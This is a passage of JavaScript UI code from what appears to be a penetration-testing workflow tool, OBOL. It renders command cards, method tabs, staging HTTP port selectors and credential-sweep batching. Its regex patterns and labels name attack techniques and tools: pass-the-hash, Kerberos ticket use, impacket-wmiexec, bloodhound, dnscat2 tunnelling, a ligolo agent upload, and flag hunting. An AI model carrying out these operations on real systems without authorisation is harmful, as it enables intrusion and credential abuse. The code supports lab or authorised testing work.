            else if (/\{\{flag_path_local\}\}/i.test(r) && /\{\{flag_path_root\}\}/i.test(r)) tag = '(both)';
            else if (/\b(?:find|dir)\b/i.test(r) && !/\b(?:cat|type)\b/i.test(r)) tag = '(locate)';
            else if (/\b(?:cat|type)\b/i.test(r) && /\bwhoami\b/i.test(r)) tag = '(read)';
            else if (/impacket-wmiexec\b.*'whoami/i.test(r)) tag = '(cmd)';
            else if (/\s-H\s|\s--hashes\b|-hashes\b/i.test(r)) tag = '(PTH)';
            else if (/\s-k\b|KRB5CCNAME/i.test(r)) tag = '(Kerberos)';
            else if (/\s-p\s/.test(r)) tag = '(pass)';
            else if (/\b--users\b/i.test(r)) tag = '(--users)';
            else if (/-u\s+''\s+-p\s+''/.test(r)) tag = '(null)';
            else if (/\b--pass-pol\b/i.test(r)) tag = '(--pass-pol)';
            else if (/\busersfile\b/i.test(r)) tag = '(list)';
            else if (/\/d:\{\{domain\}\}/i.test(r)) tag = '(domain)';
            else if (/xfreerdp/i.test(r)) tag = '(local)';
            else if (/\bbloodhound\b/i.test(r)) tag = (st.execLocus === 'onhost' ? '(Target)' : '(Kali)');
            else if (/window\s+-i\b/i.test(r)) tag = '(window)';
            else if (/dnscat2-server/i.test(r)) tag = '(server)';
            else if (/\.\/dnscat\b/i.test(r)) tag = '(client)';
            if (tag && lbl.toLowerCase().indexOf(tag.replace(/[()]/g, '').toLowerCase()) < 0) {
              return lbl + ' ' + tag;
            }
            return lbl;
          });
          var candCounts = {};
          cands.forEach(function (c) { candCounts[c] = (candCounts[c] || 0) + 1; });
          var seen = {};
          for (var j = 0; j < idxs.length; j++) {
            var c = cands[j];
            if (candCounts[c] > 1) {
              seen[c] = (seen[c] || 0) + 1;
              out[idxs[j]] = c + ' #' + seen[c];
            } else {
              out[idxs[j]] = c;
            }
          }
        });
        return out;
      }
      function deriveMethodShortSub(it) {
        if (it.methodLabel) {
          var mLbl = String(it.methodLabel);
          if (/\{\{(?:http_port|lhttp_port|stage_port)(?:\|[^}]*)?\}\}/.test(mLbl)) {
            return mLbl.replace(/\{\{(?:http_port|lhttp_port|stage_port)(?:\|[^}]*)?\}\}/g, resolveActiveStagePortForItem(it));
          }
          if (it.method === 'http' && /\bHTTP\s*:8000\b/i.test(mLbl)) {
            return mLbl.replace(/:8000\b/, ':' + resolveActiveStagePortForItem(it));
          }
          return mLbl;
        }
        return deriveCmdShortLabel(it);
      }
      visItems.forEach(function (it) {
        if (it.methodKey) {
          var existingM = methodByKey[it.methodKey];
          if (!existingM) {
            existingM = { key: it.methodKey, sub: deriveMethodShortSub(it), steps: [] };
            methodByKey[it.methodKey] = existingM;
            methods.push(existingM);
          }
          existingM.steps.push(it);
        } else {
          methods.push({ key: 'cmd:' + it.index, sub: deriveMethodShortSub(it), steps: [it] });
        }
      });

      var activeMethodIdx = -1;
      for (var mi0 = 0; mi0 < methods.length; mi0++) {
        if (methods[mi0].steps.some(function (st) { return st.isLead || (!hasBatchLead && st.index === selIdx); })) {
          activeMethodIdx = mi0;
          break;
        }
      }
      if (activeMethodIdx < 0) {
        for (var mi1 = 0; mi1 < methods.length; mi1++) {
          if (methods[mi1].steps.some(function (st) { return !st.ran && !st.stepLocked; })) {
            activeMethodIdx = mi1;
            break;
          }
        }
      }
      if (activeMethodIdx < 0) activeMethodIdx = 0;

      function renderSingleMethodPane(mObj, isActivePane) {
        var mSteps = mObj.steps || [];
        if (!mSteps.length) return '';
        var activeSt = null;
        if (isActivePane) {
          activeSt = mSteps.filter(function (st) { return st.isLead || (!hasBatchLead && st.index === selIdx); })[0] || null;
        }
        if (!activeSt) {
          activeSt = mSteps.filter(function (st) { return !st.settledStep && !st.ran && !st.stepLocked; })[0]
            || mSteps.filter(function (st) { return !st.stepLocked; })[0]
            || mSteps[0];
        }
        var stHtml = activeSt.html;
        if (isActivePane && !activeSt.stepLocked && stHtml.indexOf('ns-cmd active') < 0) {
          stHtml = stHtml.replace('class="ns-cmd', 'class="ns-cmd active');
        }
        var usesStagePort = mSteps.some(function (st) {
          var rr = String((st && st.rawRun) || '');
          return /http\.server\s+\{\{(?:http_port|lhttp_port|stage_port)(?:\|[^}]*)?\}\}|\{\{(?:lhost|attacker_ip)\}\}:\{\{(?:http_port|lhttp_port|stage_port)(?:\|[^}]*)?\}\}|\{\{(?:lhttp_port|stage_port)(?:\|[^}]*)?\}\}/i.test(rr);
        });
        var stagePortBarHtml = '';
        if (usesStagePort) {
          var curStagePort = resolveActiveStagePortForItem(activeSt || mSteps[0]);
          var stageState = (OBOL.command && typeof OBOL.command.resolveStagingHttpState === 'function')
            ? OBOL.command.resolveStagingHttpState(eng, facts, params, { action: action, command: (activeSt && activeSt.rawRun) || '', target: cardTargetIp })
            : { busyPorts: {}, portOwners: {} };
          var busyMap = (stageState && stageState.busyPorts) || {};
          var stageOwners = (stageState && stageState.portOwners) || {};
          var portEntries = (eng && eng.ports && eng.ports.entries) || {};
          var rootTargetsForStage = (OBOL.ports && typeof OBOL.ports.collectRootFlagTargets === 'function')
            ? OBOL.ports.collectRootFlagTargets(eng, facts)
            : {};
          var servesArsenalForStage = Boolean(stageState && stageState.servesTools);
          var presetPorts = ['8000', '8080', '80', '443', '8443'];
          var isCustomPort = presetPorts.indexOf(curStagePort) < 0;
          var curStageOwner = (OBOL.ports && typeof OBOL.ports.describePortOwner === 'function')
            ? OBOL.ports.describePortOwner(eng, facts, curStagePort, { fallbackOwner: stageOwners[curStagePort], currentTarget: cardTargetIp, servesArsenal: servesArsenalForStage, forRole: 'staging' })
            : null;
          var curStageCallout = (curStageOwner && curStageOwner.callout) ? curStageOwner.callout : '';
          stagePortBarHtml = '<div class="ns-stage-port-bar ns-socks-bar" role="group" aria-label="Staging HTTP port" style="justify-content:flex-start;gap:6px;margin-top:4px">'
            + '<span class="ns-stage-port-lbl" style="font-size:11px;font-weight:700;letter-spacing:0.04em;opacity:0.85">STAGING PORT:</span>'
            + presetPorts.map(function (pt) {
                var on = (curStagePort === pt);
                var ent = portEntries[pt];
                var ownerDesc = (OBOL.ports && typeof OBOL.ports.describePortOwner === 'function')
                  ? OBOL.ports.describePortOwner(eng, facts, pt, { fallbackOwner: stageOwners[pt], currentTarget: cardTargetIp, servesArsenal: servesArsenalForStage, forRole: 'staging' })
                  : null;
                var entReclaimable = ownerDesc ? ownerDesc.lingering : Boolean(ent && (ent.reclaimable || ((ent.role === 'shell-listener' || ent.role === 'Shell Listener') && ent.target && rootTargetsForStage[ent.target])));
                var entReusable = ownerDesc ? ownerDesc.reusableArsenal : Boolean(ent && servesArsenalForStage && (ent.role === 'http-staging' || ent.role === 'HTTP Server') && ent.servesArsenal && ent.status !== 'conflict');
                var isSameTempHttp = Boolean(ownerDesc && ownerDesc.occupied && !ownerDesc.lingering && !busyMap[pt] && (ownerDesc.role === 'http-staging' || ownerDesc.role === 'HTTP Server') && !entReusable && (!ownerDesc.targetIp || !cardTargetIp || ownerDesc.targetIp === cardTargetIp));
                var isLingering = Boolean(ownerDesc ? ownerDesc.lingering : entReclaimable);
                var isBusy = Boolean(!isLingering && !entReusable && !isSameTempHttp && (busyMap[pt] || (ownerDesc && ownerDesc.occupied) || (ent && ent.status && ent.status !== 'free' && ent.status !== 'closed' && !entReclaimable)));
                var showTag = (isBusy || isLingering) && !entReusable && !isSameTempHttp;
                var pillTag = (ownerDesc && ownerDesc.pillTag) || 'busy';
                var pillTitle = (ownerDesc && ownerDesc.tooltip) || (isBusy ? ('Port ' + pt + ' is currently marked busy/in use; click to force override') : '');
                var btnStyle = on
                  ? ' style="background:rgba(56,139,253,0.22);border-color:rgba(56,139,253,0.7);color:#79c0ff"'
                  : (isLingering ? ' style="border-color:rgba(210,153,34,0.55);color:#e3b341"' : '');
                return '<button type="button" class="ns-stage-port-btn ns-socks-toggle' + (on ? ' on' : '') + (isBusy ? ' is-busy' : '') + (isLingering ? ' is-lingering' : '') + '"'
                  + ' data-stage-port="' + esc(pt) + '" data-action="' + esc(action.id) + '"'
                  + ' aria-pressed="' + (on ? 'true' : 'false') + '"'
                  + btnStyle
                  + (pillTitle ? (' title="' + U.attr(pillTitle) + '"') : '')
                  + '>' + esc(pt) + (showTag ? (' (' + esc(pillTag) + ')') : '') + '</button>';
              }).join('')
            + '<input type="number" min="1" max="65535" class="ns-stage-port-custom" data-stage-port-custom="' + esc(action.id) + '" value="' + (isCustomPort ? U.attr(curStagePort) : '') + '" placeholder="custom" aria-label="Custom staging port" style="width:72px;min-height:26px;padding:2px 6px;border-radius:4px;font-size:11px;background:rgba(139,148,158,0.12);color:inherit;border:1px solid rgba(139,148,158,0.35)">'
            + '</div>'
            + (curStageCallout ? ('<div class="ns-stage-port-owner-note" style="margin-top:4px;padding:5px 8px;border-radius:4px;font-size:11px;line-height:1.35;background:rgba(210,153,34,0.12);border:1px solid rgba(210,153,34,0.38);color:#e3b341">' + esc(curStageCallout) + '</div>') : '');
        }
        if (mSteps.length <= 1) {
          if (methods.length > 1 || hasMixedExecLocus) {
            var singleExec = activeSt.execLocus || activeSt.locus || 'remote';
            return '<div class="ns-method-stepper">'
              + '<div class="ns-seq-bar ns-method-step-bar">'
              + '<span class="ns-seq-badge is-' + esc(singleExec) + '">SINGLE STEP · ' + (singleExec === 'remote' ? 'ON KALI' : 'ON TARGET SHELL') + '</span>'
              + '</div>'
              + stagePortBarHtml
              + stHtml
              + '</div>';
          }
          return stagePortBarHtml ? ('<div class="ns-method-stepper">' + stagePortBarHtml + stHtml + '</div>') : stHtml;
        }
        var stPos = mSteps.indexOf(activeSt);
        if (stPos < 0) stPos = 0;
        var stExec = activeSt.execLocus || activeSt.locus || 'remote';
        var isMultiStepSeq = mSteps.some(function (st) { return st.methodStep > 1; });
        var stBadgeTxt = (isMultiStepSeq ? 'STEP ' : 'VARIANT ') + (stPos + 1) + ' OF ' + mSteps.length + ' · ' + (stExec === 'remote' ? 'ON KALI' : 'ON TARGET SHELL');
        var pillSep = isMultiStepSeq ? '<span class="ns-step-arrow" aria-hidden="true">-&gt;</span>' : '';
        var pillLabels = resolveVariantPillLabels(mSteps, isMultiStepSeq);
        var pillsHtml = (!isMultiStepSeq && mSteps.length >= 5)
          ? ('<div class="ns-variant-picker">'
            + '<select class="ns-variant-select" data-variant-select="' + esc(action.id) + '" aria-label="Tool variants">'
            + mSteps.map(function (st, sp) {
                var on = (st === activeSt);
                var done = !!(st.settledStep || st.ran);
                var pText = pillLabels[sp] || st.stepLabel || (st.tool || ('Variant ' + (sp + 1)));
                var optVal = st.index === -1 ? 'batch' : String(st.index);
                var optTxt = (sp + 1) + '. ' + (done ? '\u2713 ' : '') + pText;
                return '<option value="' + esc(optVal) + '" data-label="' + U.attr(pText) + '"' + (done ? ' data-done="1"' : '') + (on ? ' selected' : '') + '>' + esc(optTxt) + '</option>';
              }).join('')
            + '</select></div>')
          : ('<div class="ns-seq-pills" role="group" aria-label="' + (isMultiStepSeq ? 'Method steps' : 'Tool variants') + '">'
            + mSteps.map(function (st, sp) {
                var on = (st === activeSt);
                var done = !!(st.settledStep || st.ran);
                var pText = pillLabels[sp] || st.stepLabel || (isMultiStepSeq ? ('Step ' + (sp + 1)) : (st.tool || ('Variant ' + (sp + 1))));
                return '<button type="button" class="ns-seq-pill' + (on ? ' on' : '') + (done ? ' is-done' : '') + '"'
                  + ' data-method-goto="' + esc(String(st.index)) + '" data-action="' + esc(action.id) + '" aria-pressed="' + (on ? 'true' : 'false') + '" title="' + U.attr('Click to view ' + pText) + '">'
                  + (done ? '\u2713 ' : '') + esc(pText) + '</button>';
              }).join(pillSep)
            + '</div>');
        var quickNextHtml = '';
        if (isMultiStepSeq && !activeSt.stepLocked && stPos + 1 < mSteps.length && !mSteps[stPos + 1].stepLocked) {
          var nxtIdx = mSteps[stPos + 1].index;
          var nxtLbl = activeSt.isLongServer ? ('Server Running -&gt; Step ' + (stPos + 2)) : ('Next -&gt; Step ' + (stPos + 2));
          quickNextHtml = '<button type="button" class="btn-ghost ns-seq-next-btn" data-method-goto="' + esc(String(nxtIdx)) + '" data-action="' + esc(action.id) + '">' + nxtLbl + '</button>';
        }
        return '<div class="ns-method-stepper">'
          + '<div class="ns-seq-bar ns-method-step-bar">'
          + '<span class="ns-seq-badge is-' + esc(stExec) + '">' + stBadgeTxt + '</span>'
          + pillsHtml
          + quickNextHtml
          + '</div>'
          + stagePortBarHtml
          + stHtml
          + '</div>';
      }

      if (methods.length <= 1) {
        rows = methods.length ? renderSingleMethodPane(methods[0], true) : '';
      } else {
        var allMethodsKey = (action.id || 'move') + ':' + (cardTargetIp || 'host') + ':methods-all';
        var showAllMethods = !!openDrawers[allMethodsKey];
        var tabsHtml = '<div class="ns-method-tabs" role="tablist" aria-label="Execution methods">'
          + methods.map(function (mObj, mIdx) {
              var on = (!showAllMethods && mIdx === activeMethodIdx);
              var targetSt = mObj.steps.filter(function (st) { return !st.settledStep && !st.ran && !st.stepLocked; })[0]
                || mObj.steps.filter(function (st) { return !st.stepLocked; })[0]
                || mObj.steps[0];
              var gotoVal = targetSt && targetSt.index === -1 ? 'batch' : String(targetSt ? targetSt.index : 0);
              var unlockedSteps = mObj.steps.filter(function (st) { return !st.stepLocked; });
              var allDone = unlockedSteps.length > 0 && unlockedSteps.every(function (st) { return st.settledStep || st.ran; });
              return '<button type="button" role="tab" class="ns-method-tab' + (on ? ' on' : '') + (allDone ? ' is-done' : '') + '"'
                + ' aria-selected="' + (on ? 'true' : 'false') + '"'
                + ' data-method-goto="' + esc(gotoVal) + '" data-action="' + esc(action.id) + '">'
                + '<span class="ns-method-num">Method ' + (mIdx + 1) + (allDone ? ' \u2713' : '') + '</span>'
                + (mObj.sub ? ('<span class="ns-method-sub">' + esc(mObj.sub) + '</span>') : '')
                + '</button>';
            }).join('')
          + '<button type="button" class="ns-method-all-btn' + (showAllMethods ? ' on' : '') + '"'
          + ' data-method-all="' + esc(allMethodsKey) + '" data-action="' + esc(action.id) + '"'
          + ' aria-pressed="' + (showAllMethods ? 'true' : 'false') + '"'
          + ' title="' + (showAllMethods ? 'Return to compact single-method tabs' : 'Expand all methods vertically') + '">'
          + (showAllMethods ? 'Compact' : ('All (' + methods.length + ')')) + '</button>'
          + '</div>';
        if (showAllMethods) {
          rows = tabsHtml + '<div class="ns-methods-expanded">'
            + methods.map(function (mObj, mIdx) {
                var hd = '<div class="ns-method-exp-hd">Method ' + (mIdx + 1) + (mObj.sub ? (' · ' + esc(mObj.sub)) : '') + '</div>';
                return '<div class="ns-method-exp-block">' + hd + renderSingleMethodPane(mObj, mIdx === activeMethodIdx) + '</div>';
              }).join('')
            + '</div>';
        } else {
          rows = tabsHtml + renderSingleMethodPane(methods[activeMethodIdx], true);
        }
        if (focusMode) {
          rows += '<div class="ns-focus-alts"><a class="ns-chip-lib" href="#/library/moves?q=' + esc(action.id) + '">Open In Library -&gt;</a></div>';
        }
      }
    }

    // Only render locked-command teasers when the card currently has zero runnable commands to focus on.
    var hasVisibleRunnable = items.some(function (it) { return !it.hidden; });
    if (!hasVisibleRunnable) {
      var needs = Object.keys(gatedNeeds);
      if (needs.length) {
        rows += '<div class="ns-cmd-locked" role="note">' + OBOL.ic('lock')
          + '<span>More unlocks once you have ' + esc(humanList(needs)) + '.</span></div>';
      }
      Object.keys(unavailableVariants).forEach(function (reason) {
        rows += '<div class="ns-cmd-locked" role="note">' + OBOL.ic('lock') + '<span>' + esc(reason) + '</span></div>';
      });
    }
    return bhHopBanner + flagProofBanner + rows;
  }
  // "a, b and c" from a short list, for the unlocks affordance.
  function humanList(a) {
    if (a.length <= 1) return a[0] || '';
    if (a.length === 2) return a[0] + ' and ' + a[1];
    return a.slice(0, -1).join(', ') + ' and ' + a[a.length - 1];
  }

  function actionTargetLabel(action, facts, eng, focusedTarget) {
    if (action.contextTarget) return action.contextTarget;
    // 1. If currently focused on a specific target:
    if (focusedTarget) return focusedTarget;

    // 2. If in Engagement-Wide mode (or no target focused):
    var gates = (action.requires_all || []).concat(action.requires_any || []);
    var rawFacts = (facts && facts.all) ? facts.all() : ((eng && eng.facts) || []);
    var hostScopes = {};
    rawFacts.forEach(function (f) {
      if (!f || !f.scope) return;
      var m = /^host:([^\s:]+)/.exec(f.scope);
      if (m && gates.indexOf(f.kind) >= 0) {
        hostScopes[m[1]] = (hostScopes[m[1]] || 0) + 1;
      }
    });
    var matchedIps = Object.keys(hostScopes);
    if (matchedIps.length === 1) return matchedIps[0];
    if (matchedIps.length > 1) return matchedIps.join(', ');

    // 3. Check if domain-scoped
    var isDomain = rawFacts.some(function (f) {
      return f && f.scope && (f.scope.indexOf('domain:') === 0) && gates.indexOf(f.kind) >= 0;
    });
    if (isDomain) return 'Domain';

    // 4. Fallback to engagement active/default target IP if known
    var defaultIp = (eng && eng.params && eng.params.target) || ((eng && eng.targets && eng.targets[0]) ? (eng.targets[0].ip || eng.targets[0].id) : '');
    if (defaultIp) return defaultIp;

    return null;
  }

  function hasRunnableCmdAtLocus(action, facts, filled, loc) {
    var cmds = (action && action.commands) || [];
    for (var i = 0; i < cmds.length; i++) {
      var commandFacts = facts && facts.forAction ? facts.forAction(action, cmds[i]) : facts;
      if (OBOL.pack.commandSettled(cmds[i], commandFacts)) continue;
      if (action.eligible && commandFacts && !action.eligible(commandFacts)) continue;
      if (OBOL.pack.commandIsEligible && !OBOL.pack.commandIsEligible(cmds[i], commandFacts, action)) continue;
      if (OBOL.pack.commandLocus(cmds[i]) === loc && !cmdGated(filled[i])) return true;
    }
    return false;
  }

  function effectiveLocus(action, facts, filled, selLocus) {
    var loci = OBOL.pack.moveCommandLoci(action, facts);
    if (!loci.both) {
      return loci.onhost ? 'onhost' : (loci.remote ? 'remote' : selLocus);
    }
    var other = selLocus === 'remote' ? 'onhost' : 'remote';
    if (!hasRunnableCmdAtLocus(action, facts, filled, selLocus) && hasRunnableCmdAtLocus(action, facts, filled, other)) return other;
    return selLocus;
  }

  function renderPathChooserRegion(action, pc, pcOpen, selIdx) {
    if (!action) return '';
    var hasMap = !!(OBOL.pathChooser && OBOL.pathChooser.ACTION_TO_DECK && OBOL.pathChooser.ACTION_TO_DECK[action.id]);
    var hasGroups = !!(pc && pc.groups && pc.groups.length);
    if (!hasGroups && !hasMap) return '';
    var readyLanes = 0, totalLanes = 0;
    if (hasGroups) {
      pc.groups.forEach(function (g) {
        (g.lanes || []).forEach(function (l) {
          totalLanes++;
          if (l.status !== 'locked') readyLanes++;
        });
      });
    }
    var countN = readyLanes || totalLanes || 3;
    var hasAlert = !!(pc && pc.needsBothFlagsOnHost);
    var isFlagAct = !!(OBOL.pack && OBOL.pack.isFlagHuntAction && OBOL.pack.isFlagHuntAction(action));
    var btnTitle = isFlagAct
      ? ((action.id === 'flag-hunt-root-windows' && hasAlert)
          ? 'Capture Both User + Root Flags in Operator Deck'
          : 'Open On-Host Flag & Shell Guide in Operator Deck')
      : 'Choose Your Path in Operator Deck';
    var btnMeta = isFlagAct
      ? ('Swap Shell / Tool →')
      : (countN + ' Ready Lane' + (countN === 1 ? '' : 's') + ' · Swap Tools →');
    return '<div class="ns-pc-wrap ns-pc-card-bridge" data-action="' + esc(action.id) + '">'
      + '<button type="button" class="ns-open-deck-btn' + (hasAlert ? ' has-alert' : '') + '" data-open-deck-action="' + esc(action.id) + '">'
      + '<span class="ns-open-deck-left"><span class="ns-pc-spark">' + OBOL.ic('branch') + '</span><span class="ns-open-deck-title">' + esc(btnTitle) + '</span></span>'
      + '<span class="ns-open-deck-meta">' + btnMeta + '</span>'
      + '</button>'
      + '</div>';
  }

  // Closed cards need only their summary. Build commands when a card is opened.
  function nsCard(action, facts, params, opts) {
    opts = opts || {};
    if (action.resolvedContext) { facts = action.resolvedContext.facts; params = action.resolvedContext.params; }
    var famClass = ' ns-ph-' + OBOL.phases.phaseOfAction(action);
    var nCmd = (action.commands || []).length, body = '';
    if (opts.selected) {
    var activeEng = OBOL.store.active() || {};
    var dirs = OBOL.workspace.tokens(activeEng);
    var cardTargetIp = (opts.targetBadge && /^\d{1,3}(?:\.\d{1,3}){3}$/.test(opts.targetBadge))
      ? opts.targetBadge
      : (action.contextTarget || (OBOL.store.activeTarget && OBOL.store.activeTarget()) || (params && params.target) || '');
    var sweepInfo = computeSweepScope(action, activeEng, params, cardTargetIp);
    var filled = opts.filled || OBOL.command.fillAll(action, facts, fillOptsForTarget(activeEng, params, cardTargetIp, action, sweepInfo));
    var isFullStepper = isGuidedStepperMove(action);
    var loci = OBOL.pack.moveCommandLoci(action, facts);
    var spansBoth = loci.both && !isFullStepper
      && hasRunnableCmdAtLocus(action, facts, filled, 'remote')
      && hasRunnableCmdAtLocus(action, facts, filled, 'onhost');
    var isFocused = (action.id === nsSel.id);
    var rawLocus = (isFocused && nsSel.userLocus && nsSel.locus) ? nsSel.locus : OBOL.pack.defaultCommandLocus(action, facts);
    var selLocus = (isFocused && nsSel.userLocus && spansBoth) ? rawLocus : effectiveLocus(action, facts, filled, rawLocus);
    var isStepper = isStepperForLocus(action, selLocus);
    var pinnedMethodIdx = !isStepper ? getPinnedMethodStep(activeEng, action.id, cardTargetIp) : -1;
    if (isFocused && pinnedMethodIdx >= 0 && action.commands && action.commands[pinnedMethodIdx]
      && (!nsSel.userLocus || OBOL.pack.commandLocus(action.commands[pinnedMethodIdx]) === selLocus)) {
      nsSel.idx = pinnedMethodIdx;
      nsSel.userCmd = true;
      if (spansBoth) {
        selLocus = OBOL.pack.commandLocus(action.commands[pinnedMethodIdx]);
        nsSel.locus = selLocus;
      }
    }
    var curSelCmd = isFocused && action.commands ? action.commands[nsSel.idx] : null;
    var curSelFacts = curSelCmd && facts && facts.forAction ? facts.forAction(action, curSelCmd) : facts;
    var curEpoch = (OBOL.pack && OBOL.pack.accessEpoch && facts) ? OBOL.pack.accessEpoch(facts) : '';
    var curSelCtx = (curSelFacts && curSelFacts._resolvedContext) || action.resolvedContext || (facts && facts._resolvedContext);
    var curCheckFn = ((isStepper || (curSelCmd && curSelCmd.method_step >= 1)) && OBOL.command && OBOL.command.commandRanExactOrSig)
      ? OBOL.command.commandRanExactOrSig
      : OBOL.command.commandWasRun;
    var curSelCmdStr = (filled[nsSel.idx] && (filled[nsSel.idx].filled || filled[nsSel.idx].run)) || '';
    var curSelStagedUpload = isStepper && /^upload\s+.*\bagent\.exe\b/i.test(curSelCmdStr)
      && OBOL.pack && OBOL.pack.isToolStagedOnHost
      && OBOL.pack.isToolStagedOnHost({ key: 'ligolo_agent_win', file: 'agent.exe' }, curSelFacts, { factsOnly: true });
    var curSelTried = curSelCmd ? (
      curSelStagedUpload
      || curCheckFn(curSelCmdStr, activeEng.activities || [], params, cardTargetIp, curEpoch)
      || cmdWasTriedInEpoch(action, curSelCmd, filled[nsSel.idx], activeEng, curEpoch, cardTargetIp, curSelCtx)
    ) : false;
    var pinnedSeqIdx = (isStepper && activeEng.ui && activeEng.ui.seqStepByAction && typeof activeEng.ui.seqStepByAction[action.id] === 'number')
      ? activeEng.ui.seqStepByAction[action.id] : -1;
    var hasPinnedSeqStep = pinnedSeqIdx >= 0;
    var isManualStepReview = isStepper && nsSel.userCmd && nsSel.manualReviewStep === nsSel.idx;
    var isManualMethodStep = !!(isFocused && curSelCmd && ((pinnedMethodIdx >= 0 && pinnedMethodIdx === nsSel.idx) || (nsSel.userCmd && nsSel.manualMethodStep === nsSel.idx)));
    var defaultSelIdx = firstCmdIndexForLocus(action, selLocus, facts, filled);
    var curSelInvalid = !curSelCmd
      || (spansBoth && OBOL.pack.commandLocus(curSelCmd) !== selLocus)
      || (!isManualMethodStep && OBOL.pack.commandSettled(curSelCmd, curSelFacts))
      || (!isManualMethodStep && cmdGated(filled[nsSel.idx]))
      || (hasPinnedSeqStep && (nsSel.idx !== pinnedSeqIdx || (!isManualStepReview && curSelTried)))
      || (!nsSel.userCmd && !hasPinnedSeqStep && (curSelTried || (pinnedMethodIdx < 0 && nsSel.idx !== defaultSelIdx)));
    var selIdx = (isFocused && !curSelInvalid) ? nsSel.idx : defaultSelIdx;
    if (isFocused && curSelInvalid && !nsSel.batchSelected) {
      nsSel.idx = selIdx;
      nsSel.userCmd = false;
    }
    if (isFocused && isStepper && action.commands && action.commands[selIdx]) {
      selLocus = OBOL.pack.commandLocus(action.commands[selIdx]);
      nsSel.locus = selLocus;
    }
    var pc = (OBOL.pathChooser && OBOL.pathChooser.build) ? OBOL.pathChooser.build(action, facts, params, filled, activeEng) : null;
    var hasDeckMap = !!(OBOL.pathChooser && OBOL.pathChooser.ACTION_TO_DECK && OBOL.pathChooser.ACTION_TO_DECK[action.id]);
    var pcHtml = (pc || hasDeckMap) ? renderPathChooserRegion(action, pc, false, selIdx) : '';
    var toggle = spansBoth
      ? '<div class="ns-toggle" role="group" aria-label="Where to run this">'
        + '<span class="ns-toggle-k">Run from:</span>'
        + '<button type="button" data-locus="remote" class="' + (selLocus === 'remote' ? 'on' : '') + '" aria-pressed="' + (selLocus === 'remote') + '" title="Run remotely from your Kali terminal">Remote (Kali)</button>'
        + '<button type="button" data-locus="onhost" class="' + (selLocus === 'onhost' ? 'on' : '') + '" aria-pressed="' + (selLocus === 'onhost') + '" title="Run inside an interactive shell on the target host">On-Host Shell</button>'
        + '</div>' : '';
    var sweepBarHtml = sweepInfo ? renderSweepScopeBar(action, sweepInfo) : '';
    var webStripHtml = renderWebSurfaceStrip(action, facts, activeEng, cardTargetIp);
    var multiListenerHtml = renderMultiListenerHint(action, facts, cardTargetIp);
    var savedSw1 = activeEng && activeEng.ui && activeEng.ui.sweepScopeByAction && activeEng.ui.sweepScopeByAction['validate-credential'];
    var userPickedSweep1 = !!(savedSw1 && sweepInfo && savedSw1.sig === sweepInfo.sig);
    var sweepHostIps1 = (userPickedSweep1 && sweepInfo && Array.isArray(sweepInfo.selectedTokens))
      ? sweepInfo.selectedTokens.filter(function (tok) { return tok && tok.indexOf('/') < 0; })
      : [];
    var focusSweepOverrideIps = null;
    if (sweepHostIps1.length) {
      focusSweepOverrideIps = sweepHostIps1;
    } else if (action.id === 'validate-credential' && activeEng && activeEng.activeTarget && cardTargetIp === activeEng.activeTarget && sweepInfo && Array.isArray(sweepInfo.hosts)) {
      var focusHostEntry = sweepInfo.hosts.find(function (h) { return h && h.ip === cardTargetIp; });
      if (focusHostEntry && focusHostEntry.status && !focusHostEntry.status.needsSweep) {
        focusSweepOverrideIps = [cardTargetIp];
      }
    }
    var explicitCredSelCard = _hasManualUntestedCredSel(activeEng, cardTargetIp);
    var isCardIndividualFocus = !!(nsSel.individualCredFocus && (!cardTargetIp || !nsSel.individualCredTarget || nsSel.individualCredTarget === cardTargetIp));
    var manualCardCredId = explicitCredSelCard && OBOL.context && OBOL.context.manualSelectedId ? OBOL.context.manualSelectedId(activeEng, cardTargetIp) : '';
    var rawMassSweep = (action.id === 'validate-credential' && activeEng && Array.isArray(activeEng.targets) && activeEng.targets.length >= 1)
      ? computeMassCredSweep(
          activeEng,
          focusSweepOverrideIps,
          (explicitCredSelCard && !nsSel.batchSelected && manualCardCredId)
            ? { scopedCredId: manualCardCredId, focusIp: cardTargetIp }
            : (cardTargetIp ? { focusIp: cardTargetIp } : undefined)
        )
      : null;
    var massSweepAllowed = !!(rawMassSweep && rawMassSweep.command && (
      activeEng.targets.length >= 2
      || rawMassSweep.creds.length > 1
      || (rawMassSweep.cmdCount || 0) >= 2
    ));
    var massSweep = massSweepAllowed ? rawMassSweep : null;
    var cardBatchMultiCmds = !!(massSweep && ((massSweep.cmdCount || 0) >= 2 || (massSweep.command && massSweep.command.indexOf(' ; ') >= 0)));
    var useBatchLead = !!(massSweep && massSweep.command && massSweep.creds.length >= 1 && !isCardIndividualFocus && (nsSel.batchSelected || !explicitCredSelCard || cardBatchMultiCmds));
    var selFilledCmd = (filled[selIdx] && !cmdGated(filled[selIdx]) && filled[selIdx].filled) || '';
    if (!selFilledCmd && action.commands && action.commands[selIdx] && action.commands[selIdx].method) {
      for (var mfi = 0; mfi < action.commands.length; mfi++) {
        if (action.commands[mfi] && action.commands[mfi].method === action.commands[selIdx].method && filled[mfi] && !cmdGated(filled[mfi]) && filled[mfi].filled) {
          selFilledCmd = filled[mfi].filled;
          break;
        }
      }
    }
    var defaultIngestCmd = (useBatchLead && (!nsSel.userCmd || nsSel.batchSelected))
      ? massSweep.command
      : (selFilledCmd || (filled[0] && filled[0].filled) || '');
    var leadTip = action.id === 'nmap-vuln-scripts'
      ? '<div class="ns-card-tip"><strong>Optional 2-Part Follow-Up:</strong> Command 1 runs fast port-tailored NSE discovery scripts; Command 2 runs the full blanket <code>--script vuln</code> sweep (slower - best run in a parallel terminal tab while working other moves). Pasting either command settles only that command so you can run both; click <strong>Dismiss Scan / Mark Done</strong> at any time to hide this card.</div>'
      : (opts.suggested
        ? '<div class="ns-card-tip">After running a command, click <strong>Paste Output</strong> so OBOL reads the result (or click <strong>Ran - Nothing Found</strong> inside Paste Output if it came back empty).</div>'
        : '');
    var isFlagBtnAct = !!(OBOL.pack && OBOL.pack.isFlagHuntAction && OBOL.pack.isFlagHuntAction(action));
    var doneBtnLabel = action.id === 'nmap-vuln-scripts'
      ? 'Dismiss Scan / Mark Done'
      : (isFlagBtnAct ? 'No Flag On Host (Mark N/A)' : 'Mark Done');
    var doneBtnExtra = action.id === 'nmap-vuln-scripts'
      ? ' data-sweep-dismiss="1"'
      : (isFlagBtnAct ? ' data-flag-mark-na="1" title="Mark this host flag slot as N/A (verified no flag file on this machine)"' : '');
    var enumUploadCalloutHtml = '';
    if (action && (action.id === 'windows-enum' || action.id === 'linux-enum')) {
      var hasFullEnumDone = !!(facts && typeof facts.has === 'function' && facts.has('host.local_enum'));
      var activeEnumStepObj = (action.commands && action.commands[selIdx]) || {};
